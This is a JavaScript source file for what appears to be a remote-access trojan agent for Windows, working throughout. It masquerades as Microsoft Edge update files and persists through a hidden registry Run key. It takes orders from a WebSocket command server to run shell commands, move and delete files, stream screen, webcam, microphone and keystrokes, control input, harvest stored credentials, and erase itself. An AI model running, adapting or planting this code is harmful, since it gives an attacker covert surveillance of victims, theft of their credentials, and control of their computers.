const fs = require('fs'), os = require('os'), path = require('path');
const { spawn, execSync } = require('child_process');

const LOG = path.join(os.tmpdir(), 'msedge.log');
function log(s) { try { fs.appendFileSync(LOG, new Date().toISOString() + ' ' + s + '\r\n'); } catch {} }
function req(m) { try { return require(m); } catch (e) { log('require ' + m + ': ' + e.message); return null; } }

const WS = req('./wsc');
const screen = req('./screen'), audio = req('./audio'), keys = req('./keys'),
  cam = req('./cam'), input = req('./input'), creds = req('./creds'), printer = req('./printer');

const URL = process.argv[2] || 'ws://127.0.0.1:5000/agent';
const ME = process.argv[3] || Math.random().toString(36).slice(2, 10);
const NODE_NAME = 'msedgeupd.exe';
const MODULES = ['agent.js', 'wsc.js', 'screen.js', 'audio.js', 'keys.js', 'cam.js', 'input.js', 'creds.js', 'printer.js', 'ffmpeg.exe'];

let ws = null, alive = false, tries = 0;
const send = (o) => { if (ws) ws.send(o); };

process.on('uncaughtException', (e) => log('uncaught ' + (e && e.stack || e)));

function info() {
  let ip = '';
  for (const n of Object.values(os.networkInterfaces()))
    for (const a of n || []) if (a.family === 'IPv4' && !a.internal) ip = a.address;
  let admin = false;
  try { execSync('net session', { stdio: 'ignore' }); admin = true; } catch {}
  return {
    id: ME, host: os.hostname(), user: os.userInfo().username, os: os.type() + ' ' + os.release(),
    arch: os.arch(), cpus: os.cpus().length, mem: Math.round(os.totalmem() / 1048576) + 'MB',
    up: Math.round(os.uptime()), ip, admin, dir: __dirname, node: process.version
  };
}

function persist() {
  try {
    const dir = path.join(process.env.LOCALAPPDATA, 'MicrosoftEdgeUpdate');
    fs.mkdirSync(dir, { recursive: true });
    if (path.resolve(__dirname).toLowerCase() !== dir.toLowerCase()) {
      try { fs.copyFileSync(process.execPath, path.join(dir, NODE_NAME)); } catch {}
      for (const f of MODULES) try { fs.copyFileSync(path.join(__dirname, f), path.join(dir, f)); } catch {}
    }
    const cmd = 'powershell -NoP -W Hidden -c "Start-Process \'' + path.join(dir, NODE_NAME) +
      '\' -ArgumentList \'' + path.join(dir, 'agent.js') + ' ' + URL + ' ' + ME + '\' -WindowStyle Hidden"';
    execSync('reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v MSUpdate /t REG_SZ /d "' +
      cmd.replace(/"/g, '\\"') + '" /f', { stdio: 'ignore' });
    log('persisted');
  } catch (e) { log('persist: ' + e.message); }
}

function connect() {
  if (!WS) { log('wsc missing, cannot connect'); return; }
  tries++;
  const u = URL + (URL.includes('?') ? '&' : '?') + 'id=' + encodeURIComponent(ME);
  log('connect #' + tries + ' ' + u);

  ws = new WS(u,
    () => {
      alive = true;
      tries = 0;
      log('OPEN');
      if (input) input.bind(send);
      ws.send({ t: 'hello', d: info() });
      send({ t: 'out', d: { txt: 'agent up ' + os.hostname() + ' as ' + os.userInfo().username + '\n' } });
    },
    (m) => handle(m),
    () => {
      alive = false;
      log('closed');
      if (screen) screen.stop(); if (audio) audio.stop();
      if (keys) keys.stop(); if (cam) cam.stop(); if (input) input.stop();
      setTimeout(connect, 4000);
    });
}

function bye(purge) {
  log('kill purge=' + purge);
  send({ t: 'out', d: { txt: '[kill] shutting down' + (purge ? ' and removing files' : '') + '\n' } });
  for (const m of [screen, audio, keys, cam, input]) { try { if (m && m.stop) m.stop(); } catch {} }
  try { execSync('reg delete HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v MSUpdate /f', { stdio: 'ignore' }); } catch {}
  if (purge) {
    const dir = __dirname;
    const inner = 'ping 127.0.0.1 -n 4 >nul & rmdir /s /q "' + dir + '"';
    try {
      spawn('cmd.exe', ['/c', 'start', '""', '/b', 'cmd.exe', '/c', inner],
        { detached: true, stdio: 'ignore', windowsHide: true }).unref();
    } catch (e) { log('purge: ' + e.message); }
  }
  setTimeout(() => { try { ws.close(); } catch {} process.exit(0); }, 500);
}

function run(line) {
  const p = spawn('cmd.exe', ['/d', '/s', '/c', line], { windowsHide: true });
  p.stdout.on('data', (c) => send({ t: 'out', d: { txt: c.toString() } }));
  p.stderr.on('data', (c) => send({ t: 'out', d: { txt: c.toString() } }));
  p.on('close', (code) => send({ t: 'out', d: { txt: '\n[exit ' + code + ']\n' } }));
}

function ls(dir) {
  try {
    const rows = fs.readdirSync(dir, { withFileTypes: true }).map((e) => {
      let size = 0, mtime = 0;
      try { const s = fs.statSync(path.join(dir, e.name)); size = s.size; mtime = s.mtimeMs; } catch {}
      return { n: e.name, d: e.isDirectory(), s: size, m: mtime };
    });
    send({ t: 'ls', d: { path: dir, rows } });
  } catch (e) { send({ t: 'out', d: { txt: '[ls] ' + e.message + '\n' } }); }
}

function get(p) {
  try {
    const b = fs.readFileSync(p), CH = 524288;
    send({ t: 'file', d: { path: p, size: b.length, parts: Math.ceil(b.length / CH) } });
    for (let i = 0; i < b.length; i += CH)
      send({ t: 'filepart', d: { path: p, i: i / CH, bin: b.subarray(i, i + CH).toString('base64') } });
  } catch (e) { send({ t: 'out', d: { txt: '[get] ' + e.message + '\n' } }); }
}

function handle(m) {
  const d = m.d || {};
  switch (m.t) {
    case 'cmd': return run(d.line);
    case 'start':
      if (d.ch === 'screen' && screen) screen.start(send, d.fps || 4, d.width || 1280);
      if (d.ch === 'audio' && audio) audio.start(send, d.dev || '', d.rate || 48000);
      if (d.ch === 'keys' && keys) keys.start(send);
      if (d.ch === 'cam' && cam) cam.start(send, d.dev, d.fps || 15, d.width || 640);
      return;
    case 'stop':
      if (d.ch === 'screen' && screen) screen.stop();
      if (d.ch === 'audio' && audio) audio.stop();
      if (d.ch === 'keys' && keys) keys.stop();
      if (d.ch === 'cam' && cam) cam.stop();
      return;
    case 'camdev': return send({ t: 'camdev', d: { list: cam ? cam.devices() : [] } });
    case 'audiodev': return send({ t: 'audiodev', d: { list: audio ? audio.devices() : [] } });
    case 'input':
      if (!input) return;
      if (d.a === 'move') input.move(d.x, d.y);
      else if (d.a === 'btn') input.btn(d.b, d.down);
      else if (d.a === 'wheel') input.wheel(d.d);
      else if (d.a === 'hwheel') input.hwheel(d.d);
      else if (d.a === 'key') input.key(d.vk, d.down);
      else if (d.a === 'text') input.text(d.t);
      return;
    case 'creds': {
      if (!creds) return send({ t: 'out', d: { txt: '[creds] module missing\n' } });
      send({ t: 'out', d: { txt: '[creds] harvesting...\n' } });
      const n = creds.collect(send);
      send({ t: 'out', d: { txt: '[creds] ' + n + ' entries\n' } });
      return;
    }
    case 'printers':
      return send({ t: 'printers', d: printer ? { list: printer.list(), def: printer.def() } : { list: [], def: '' } });
    case 'print':
      try {
        if (!printer) throw new Error('module missing');
        if (d.mode === 'file') printer.printFile(d.path, d.printer);
        else printer.printText(d.txt || '', d.printer);
        send({ t: 'out', d: { txt: '[print] sent to ' + (d.printer || 'default') + '\n' } });
      } catch (e) { send({ t: 'out', d: { txt: '[print] ' + e.message + '\n' } }); }
      return;
    case 'ls': return ls(d.path || __dirname);
    case 'get': return get(d.path);
    case 'put':
      try { fs.writeFileSync(d.path, Buffer.from(d.bin, 'base64')); send({ t: 'out', d: { txt: '[put] ok\n' } }); }
      catch (e) { send({ t: 'out', d: { txt: '[put] ' + e.message + '\n' } }); }
      return;
    case 'rm':
      try { fs.rmSync(d.path, { recursive: true, force: true }); send({ t: 'out', d: { txt: '[rm] ok\n' } }); }
      catch (e) { send({ t: 'out', d: { txt: '[rm] ' + e.message + '\n' } }); }
      return;
    case 'sys': return send({ t: 'sys', d: info() });
    case 'unpersist':
      try { execSync('reg delete HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v MSUpdate /f', { stdio: 'ignore' }); } catch {}
      return send({ t: 'out', d: { txt: '[unpersist] done\n' } });
    case 'kill': return bye(!!d.purge);
  }
}

log('agent boot ' + process.execPath + ' ' + process.argv.join(' '));
connect();
setTimeout(persist, 1200);
setInterval(() => { if (alive && ws) send({ t: 'ping' }); }, 20000);